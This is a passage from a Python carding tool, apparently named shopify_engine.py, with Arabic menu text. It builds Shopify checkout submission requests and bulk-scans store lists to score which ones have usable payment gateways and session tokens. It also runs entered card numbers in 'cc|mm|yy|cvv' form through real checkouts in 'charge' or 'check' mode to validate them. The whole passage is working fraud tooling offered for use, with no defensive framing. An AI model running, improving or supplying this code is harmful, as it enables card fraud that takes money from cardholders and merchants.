                        "proposedExemptions": [],
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None,
                        "signatureUuid": None,
                        "lineItemScriptChanges": [],
                        "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                },
                "attemptToken": f"{token}-{random.random()}",
                "metafields": [],
                "analytics": {
                    "requestUrl": f"{site}/checkouts/cn/{token}",
                    "pageId": page_id,
                },
            },
            "operationName": "SubmitForCompletion",
        }


# ═══════════════════════════════════════════════════════════════════════
#  Mass Sites Checker
# ═══════════════════════════════════════════════════════════════════════
def _load_sites(path: str) -> List[str]:
    if not os.path.exists(path):
        return []
    with open(path, 'r', encoding='utf-8', errors='ignore') as f:
        lines = [line.strip() for line in f if line.strip()]
    return [l for l in lines if not l.startswith('#')]


def _calculate_score(result: Dict) -> int:
    score = 0
    if result.get("product_count", 0) > 0:
        score += 20
    if result.get("has_direct_payment"):
        score += 15
    if result.get("has_pmi"):
        score += 20
    if result.get("has_session_token"):
        score += 20
    if result.get("has_stable_id"):
        score += 15
    if result.get("currency"):
        score += 5
    if result.get("gateway_gid"):
        score += 5
    return min(score, 100)


async def check_sites(sites: List[str], max_concurrent: int = MAX_CONCURRENT, verbose: bool = True) -> List[Dict]:
    semaphore = asyncio.Semaphore(max_concurrent)
    results = []

    async def worker(site: str):
        async with semaphore:
            t0 = time.time()
            r = await check_shop(site)
            elapsed = round(time.time() - t0, 2)

            result = {
                "site": clean_site(site),
                "ok": r.get("ok", False),
                "score": _calculate_score(r),
                "reasons": r.get("steps", []) if not r.get("ok") else [],
                "reason": r.get("reason", ""),
                "product_count": r.get("product_count", 0),
                "has_direct_payment": r.get("has_direct_payment", False),
                "has_direct_payment_gateway": r.get("has_direct_payment_gateway", False),
                "has_pmi": r.get("has_pmi", False),
                "has_session_token": r.get("has_session_token", False),
                "has_stable_id": r.get("has_stable_id", False),
                "price_min": r.get("price_min", 0),
                "price_max": r.get("price_max", 0),
                "currency": r.get("currency", "USD"),
                "sample_product": r.get("sample_product", ""),
                "gateway_gid": r.get("gateway_gid", ""),
                "gateway_name": r.get("gateway_name", ""),
                "elapsed": elapsed,
                "steps": r.get("steps", []),
            }
            results.append(result)

            if verbose:
                status = "✅" if result["ok"] else "❌"
                score = result["score"]
                reason = result["reason"][:40] if not result["ok"] else "OK"
                print(f"{status} [{score:3d}/100] {site[:55]:55s} ({elapsed:.1f}s) {reason}")

            return result

    await asyncio.gather(*[worker(s) for s in sites])
    return results


def _save_results(results: List[Dict], output_dir: str = None):
    if output_dir is None:
        output_dir = os.getcwd()
    os.makedirs(output_dir, exist_ok=True)

    working = [r for r in results if r.get("ok")]
    failed = [r for r in results if not r.get("ok")]

    with open(os.path.join(output_dir, "working_sites.txt"), 'w', encoding='utf-8') as f:
        for r in working:
            f.write(f"{r['site']}\n")

    with open(os.path.join(output_dir, "failed_sites.txt"), 'w', encoding='utf-8') as f:
        for r in failed:
            reasons = " | ".join(r.get("reasons", [])[:3])
            f.write(f"{r['site']} → {reasons}\n")

    with open(os.path.join(output_dir, "site_check_report.json"), 'w', encoding='utf-8') as f:
        json.dump({
            "generated_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            "total": len(results),
            "working": len(working),
            "failed": len(failed),
            "results": results,
        }, f, indent=2, ensure_ascii=False)

    with open(os.path.join(output_dir, "site_check_report.csv"), 'w', encoding='utf-8', newline='') as f:
        writer = csv.writer(f)
        writer.writerow([
            "site", "ok", "score", "product_count", "price_min", "price_max",
            "currency", "has_pmi", "has_session_token", "has_stable_id",
            "reason", "elapsed",
        ])
        for r in results:
            writer.writerow([
                r.get("site", ""), r.get("ok", False), r.get("score", 0),
                r.get("product_count", 0), r.get("price_min", 0), r.get("price_max", 0),
                r.get("currency", ""), r.get("has_pmi", False),
                r.get("has_session_token", False), r.get("has_stable_id", False),
                r.get("reason", ""), r.get("elapsed", 0),
            ])

    return working, failed, output_dir


# ═══════════════════════════════════════════════════════════════════════
#  CLI
# ═══════════════════════════════════════════════════════════════════════
async def cli_check_card():
    """فحص بطاقة"""
    print("\n💳 فحص بطاقة")
    print("=" * 60)

    site = input("رابط المتجر: ").strip()
    card = input("البطاقة (cc|mm|yy|cvv): ").strip()
    mode = input("الوضع (charge/check) [charge]: ").strip() or "charge"

    p = parse_card(card)
    if not p:
        print("❌ صيغة البطاقة غير صحيحة")
        return

    cc, mm, yy, cvv = p

    print(f"\n🏪 {site}")
    print(f"💳 {cc[:4]}****{cc[-4:]}")
    print("=" * 60)

    checker = ShopifyChecker()
    result = await checker.check(site, cc, mm, yy, cvv, mode=mode, log=print)

    print("\n" + "=" * 60)
    print("📊 النتيجة:")
    print("=" * 60)
    print(json.dumps(result, indent=2, ensure_ascii=False))


async def cli_check_sites():
    """فحص متاجر متعددة"""
    print("\n🌐 فحص متاجر متعددة")
    print("=" * 60)
    mode = input("1. من ملف\n2. لصق مباشر\nاختر (1-2): ").strip()

    sites = []
    if mode == '1':
        path = input("مسار الملف: ").strip() or "sites.txt"
        sites = _load_sites(path)
    else:
        print("الصق المتاجر (سطر لكل متجر). اضغط Enter مرتين للانتهاء:")
        buf = []
        while True:
            try:
                line = input().strip()
            except EOFError:
                break
            if not line and buf and buf[-1] == "":
                buf.pop()
                break
            buf.append(line)
        sites = [s.strip() for s in buf if s.strip()]

    if not sites:
        print("❌ لا توجد متاجر")
        return

    print(f"\n📊 فحص {len(sites)} متجر...")
    print("=" * 60)

    results = await check_sites(sites)
    results.sort(key=lambda x: (-x["score"], x["elapsed"]))

    print("\n" + "=" * 60)
    print("📊 أفضل 10 متاجر:")
    print("=" * 60)
    for i, r in enumerate(results[:10], 1):
        status = "✅" if r["ok"] else "❌"
        print(f"{i:2d}. {status} [{r['score']:3d}/100] {r['site']}")
        if r["sample_product"]:
            print(f"     💰 {r['price_min']:.2f}-{r['price_max']:.2f} {r['currency']} - {r['sample_product'][:50]}")

    working, failed, output_dir = _save_results(results)

    print("\n" + "=" * 60)
    print("📁 الملفات:")
    print(f"   ✅ working_sites.txt: {len(working)} متجر")
    print(f"   ❌ failed_sites.txt: {len(failed)} متجر")
    print(f"   📊 site_check_report.json")
    print(f"   📊 site_check_report.csv")
    print(f"   📂 {output_dir}")
    print("=" * 60)


async def cli_menu():
    while True:
        print("\n" + "=" * 60)
        print(f"🛍️  {CREDIT}")
        print("=" * 60)
        print("1. فحص بطاقة")
        print("2. فحص متاجر متعددة")
        print("3. خروج")
        print("=" * 60)

        choice = input("اختر (1-3): ").strip()

        if choice == '1':
            await cli_check_card()
        elif choice == '2':
            await cli_check_sites()
        elif choice == '3':
            print("👋 مع السلامة")
            break
        else:
            print("❌ اختيار غير صحيح")


if __name__ == "__main__":
    if len(sys.argv) > 1:
        if sys.argv[1] == "--card" and len(sys.argv) > 3:
            site, card = sys.argv[2], sys.argv[3]
            p = parse_card(card)
            if p:
                cc, mm, yy, cvv = p
                checker = ShopifyChecker()
                result = asyncio.run(checker.check(site, cc, mm, yy, cvv))
                print(json.dumps(result, indent=2, ensure_ascii=False))
        elif sys.argv[1] == "--sites" and len(sys.argv) > 2:
            sites = _load_sites(sys.argv[2])
            if sites:
                results = asyncio.run(check_sites(sites))
                _save_results(results)
        else:
            print("Usage:")
            print("  python shopify_engine.py                    # القائمة")
            print("  python shopify_engine.py --card SITE CARD   # فحص بطاقة")
            print("  python shopify_engine.py --sites FILE       # فحص متاجر")
    else:
        asyncio.run(cli_menu())
